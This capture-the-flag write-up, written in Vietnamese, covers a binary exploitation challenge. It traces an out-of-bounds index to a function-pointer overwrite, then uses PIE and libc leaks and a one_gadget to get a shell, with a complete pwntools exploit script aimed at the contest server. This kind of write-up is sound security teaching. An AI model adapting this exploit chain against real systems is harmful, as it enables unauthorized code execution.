---
title: ' Audio Workstation'

---

#  Audio Workstation
## Challenge description
> The studio lights are still on. One more session before dawn.

**Author:** Zac
## Solution
<img width="817" height="230" alt="image" src="https://github.com/user-attachments/assets/3d58f86c-86b8-42ad-a32e-b9377abe1337" />

Ta thấy chương trình bật full chế độ bảo vệ, điều này sẽ gây khó khăn rất lớn cho chúng ta.
```C++
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int result; // eax
  int v4; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v5; // [rsp+8h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  snprintf(factory_profile, 0x20u, "Studio Engineer");
  dword_40E0 = 48000;
  dword_40E4 = 72;
  snprintf(byte_40E8, 0x20u, "Nightwave Studio / A-01");
  engine = (__int64)factory_profile;
  initialize_modules();
  while ( 2 )
  {
    print_menu();
    if ( (unsigned int)__isoc99_scanf("%d", &v4) != 1 )
      return 0;
    getchar();
    switch ( v4 )
    {
      case 1:
        patch_signal_path();
        continue;
      case 2:
        inspect_signal_graph();
        continue;
      case 3:
        edit_console_imprint();
        continue;
      case 4:
        set_master_gain();
        continue;
      case 5:
        puts("Audio workstation shut down.");
        result = 0;
        break;
      default:
        puts("Unknown command.");
        continue;
    }
    break;
  }
  return result;
}
```
```C++
unsigned __int64 initialize_modules()
{
  int i; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  for ( i = 0; i <= 5; ++i )
  {
    snprintf((char *)&dsp_modules + 48 * i, 0x20u, "%s", (&module_names)[i]);
    *((_DWORD *)&unk_4140 + 12 * i) = rates_1[i];
    *((_DWORD *)&unk_4144 + 12 * i) = blocks_0[i];
    qword_4148[6 * i] = processor_for_module((unsigned int)(i + 1));
  }
  return v2 - __readfsqword(0x28u);
}
```
Ta có thể  thấy cấu trúc `dsp_module` như sau:
| offset | content | size |
| -------- | -------- | -------- |
| 0x0    | names     | 0x20     |
| 0x20    | rates     | 0x4    |
| 0x24    | blocks     | 0x4     |
| 0x28    | function_pointers    | 0x8   |

Hàm `processor_for_module` rất là vô dụng nên ta có thể bỏ qua.
```C++
unsigned __int64 patch_signal_path()
{
  unsigned int output_bus; // [rsp+0h] [rbp-10h] BYREF
  int v2; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v3; // [rsp+8h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  puts("\n=== PATCH BAY ===");
  printf("Output bus (1-5): ");
  fflush(stdout);
  if ( (unsigned int)__isoc99_scanf("%d", &output_bus) != 1 )
    exit(0);
  getchar();
  puts("1. Compressor       2. Room Reverb");
  puts("3. Parametric EQ    4. Brickwall Limiter");
  puts("5. Tape Echo        6. FM Synth");
  printf("DSP module: ");
  fflush(stdout);
  if ( (unsigned int)__isoc99_scanf("%d", &v2) != 1 )
    exit(0);
  getchar();
  if ( output_bus <= 5 && v2 > 0 && v2 <= 6 )
  {
    qword_4088[output_bus - 1] = (char *)&dsp_modules + 48 * v2 - 48;
    printf("%s routed to output bus %d.\n", (const char *)&dsp_modules + 48 * v2 - 48, output_bus);
  }
  else
  {
    puts("Invalid patch assignment.");
  }
  return v3 - __readfsqword(0x28u);
}
```
Ta thấy họ bảo nhập `output_bus (1-5)` nhưng lại so sánh `<= 5`, vậy ta có thể nhập `0` vào đó. Đây là lỗi `out of bound`.
<img width="1442" height="451" alt="image" src="https://github.com/user-attachments/assets/172f4fec-4993-4c93-b603-94abbcb12eda" />

Ta thấy với `qword_4088[-1]` là `engine`, đây cũng là một `function_pointer`.
Vậy nếu ta cho `output_bus = 0` và `v2 = 1` thì có thể gán con trỏ `&dsp_modules` vào `engine` rồi.
```C++
unsigned __int64 inspect_signal_graph()
{
  int i; // [rsp+Ch] [rbp-14h]
  __int64 output_bus; // [rsp+10h] [rbp-10h]
  unsigned __int64 v3; // [rsp+18h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  puts("\n=== AUDIO WORKSTATION STATUS ===");
  printf("Engineer: %s\n", (const char *)engine);
  printf("Session rate: %u Hz\n", *(_DWORD *)(engine + 32));
  printf("Master gain: %u dB\n", *(_DWORD *)(engine + 36));
  printf("Console imprint: %s\n", (const char *)(engine + 0x28));
  puts("\n=== SIGNAL GRAPH ===");
  for ( i = 0; i <= 4; ++i )
  {
    output_bus = qword_4088[i];
    if ( output_bus )
    {
      printf("%d. %s\n", i + 1, (const char *)output_bus);
      printf("   RATE: %u, BLOCK: %u\n", *(_DWORD *)(output_bus + 32), *(_DWORD *)(output_bus + 36));
      if ( *(_QWORD *)(output_bus + 0x28) )
        (*(void (**)(void))(output_bus + 0x28))();
    }
  }
  putchar(10);
  return v3 - __readfsqword(0x28u);
}
```
Ta thấy hàm ở `option 2` này có thể leak được `%s` của `*engine` và `*(engine+0x28)`. Nếu `bus = 0` thì `engine` trỏ tới `&dsp_module`, cái này là ở `binary`. Nên tại `*(engine+0x28)` ta có thể leak được địa chỉ của `binary`, từ đó suy ra được `PIE base`. 
Ta đặt `bus = 0` và `v2 = 1` và breakpoint tại hàm `option 2` để xem biến `*engine` có gì nào. Vì `engine` đã trỏ tới `dsp_modules` nên `*(engine + 0x28)` là `&dsp_modules + 0x28`
<img width="1328" height="282" alt="image" src="https://github.com/user-attachments/assets/b87830fa-5502-46bf-a307-dd7f61ca9f58" />

Và nó trỏ tới một địa chỉ binary, vì vậy lệnh ==printf("Console imprint: %s\n", (const char *)(engine + 0x28));== có thể leak được binary.
```C++
unsigned __int64 edit_console_imprint()
{
  __int64 v0; // rbx
  unsigned __int64 v2; // [rsp+8h] [rbp-18h]

  v2 = __readfsqword(0x28u);
  puts("\n=== CONSOLE METADATA ===");
  printf("New imprint: ");
  fflush(stdout);
  if ( !fgets((char *)(engine + 0x28), 32, stdin) )
    exit(0);
  v0 = engine;
  *(_BYTE *)(v0 + strcspn((const char *)(engine + 0x28), "\n") + 40) = 0;
  puts("Console imprint updated.");
  return v2 - __readfsqword(0x28u);
}
```
Ở `option 3`, ta có thể điều khiển `*(engine + 0x28)` theo ý muốn của mình. Tại `option 2` có chạy ==(*(void (**)(void))(output_bus + 0x28))();==. Trong assembly là:
<img width="1088" height="675" alt="image" src="https://github.com/user-attachments/assets/854d7c64-8a8f-4432-a86d-cb02a9deeb79" />

Vậy nếu ban đầu (tại bus = 0), `engine` trỏ vào `&dsp_modules`, ta điều khiển `*(engine + 0x28)` cũng như diều khiển được `&dsp_modules + 0x28`. 

Vì `option 2` có check `if (output_bus)` thì mới chạy hàm trỏ tới `*(_QWORD *)(output_bus + 0x28)`, nên ta phải cho `output_bus = 1`. 

Ta đặt breakpoint ngay tại `call rax` thì thấy các thanh ghi như sau:
<img width="1617" height="710" alt="image" src="https://github.com/user-attachments/assets/302270fd-31d1-45dc-a7a6-40c877e3f938" />

Ta thấy tại thanh ghi `rdi` đang trỏ tới địa chỉ `libc`. Vậy thay vì `call` một địa chỉ `endbr4` như ảnh thì mình call `puts@plt`. Vậy là ta đã leak được địa chỉ `libc`.

Vậy đầu tiên là ta gọi `option 1`, đặt `bus = 0`, sau đó gọi `option 3` để điều khiển địa chỉ `*(engine + 0x28)`, ở đây là `&dsp_modules + 0x28` thành `puts@plt`. Rồi ta gọi `option 1` để đặt `bus = 1`, sau đó gọi `option 2` để thực hiện `&dsp_modules + 0x28`, (ở đây là `puts@plt`), thế là leak được địa chỉ `libc`.

Ta dùng `onne_gadget` để xem có thanh ghi nào thỏa không.
<img width="865" height="191" alt="image" src="https://github.com/user-attachments/assets/9732dfed-4eba-46e8-848b-c3346fa24ae8" />

Tại `call rax` thì ta thấy `r10` và `rdx` bằng `0` nên thỏa gadget này.
Vậy ta cũng làm như trên nhưng thay vì `puts@plt` thì ta thay thế địa chỉ `gadget` này vào là lấy được shell.
```python!
#!/usr/bin/env python3

from pwn import *

exe = ELF("./vuln_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe
context.log_level = "debug"
# p = process(exe.path)
# p = gdb.debug(exe.path, gdbscript='''
# brva 0x182e
# c
# ''')
p = remote("45.122.249.68",10352)
p.sendlineafter(b"Choice: ", b"1")
p.sendlineafter(b"Output bus (1-5): ", b"0")
p.sendlineafter(b"DSP module: ", b"1")
p.sendlineafter(b"Choice: ", b"2")

# Leak binary
p.recvuntil(b"Console imprint: ")
PIE_leak = u64(p.recv(6).ljust(8, b"\x00"))
PIE_base = PIE_leak - 0x11c9
print(hex(PIE_leak))
print(hex(PIE_base))

# leak libc
p.sendlineafter(b"Choice: ", b"3")
p.sendlineafter(b"New imprint: ", p64(exe.plt['puts'] + PIE_base))
p.sendlineafter(b"Choice: ", b"1")
p.sendlineafter(b"Output bus (1-5): ", b"1")
p.sendlineafter(b"DSP module: ", b"1")
p.sendlineafter(b"Choice: ", b"2")
p.recvuntil(b"RATE: ")
p.recvline()
libc_leak = u64(p.recv(6).ljust(8, b"\x00"))
libc_base = libc_leak - 0x61fe0
print(hex(libc_leak))
print(hex(libc_base))

# execute one_gadget
p.sendlineafter(b"Choice: ", b"1")
p.sendlineafter(b"Output bus (1-5): ", b"0")
p.sendlineafter(b"DSP module: ", b"1")
one_gadget = 0xebbc5 + libc_base
p.sendlineafter(b"Choice: ", b"3")
p.sendlineafter(b"New imprint: ", p64(one_gadget))
p.sendlineafter(b"Choice: ", b"1")
p.sendlineafter(b"Output bus (1-5): ", b"1")
p.sendlineafter(b"DSP module: ", b"1")
p.sendlineafter(b"Choice: ", b"2")

p.interactive()
```
<img width="330" height="663" alt="image" src="https://github.com/user-attachments/assets/9dd56fa8-d966-4dab-abb1-9e64863a1fa1" />

flag: `W1{n1ghtw4v3_n3v3r_f4d3s}`
Bài này khá hay và cho mình thêm nhiều kiến thức mới, mình cảm ơn author và câu lạc bộ vì đã ra một cái đề hay như vậy.
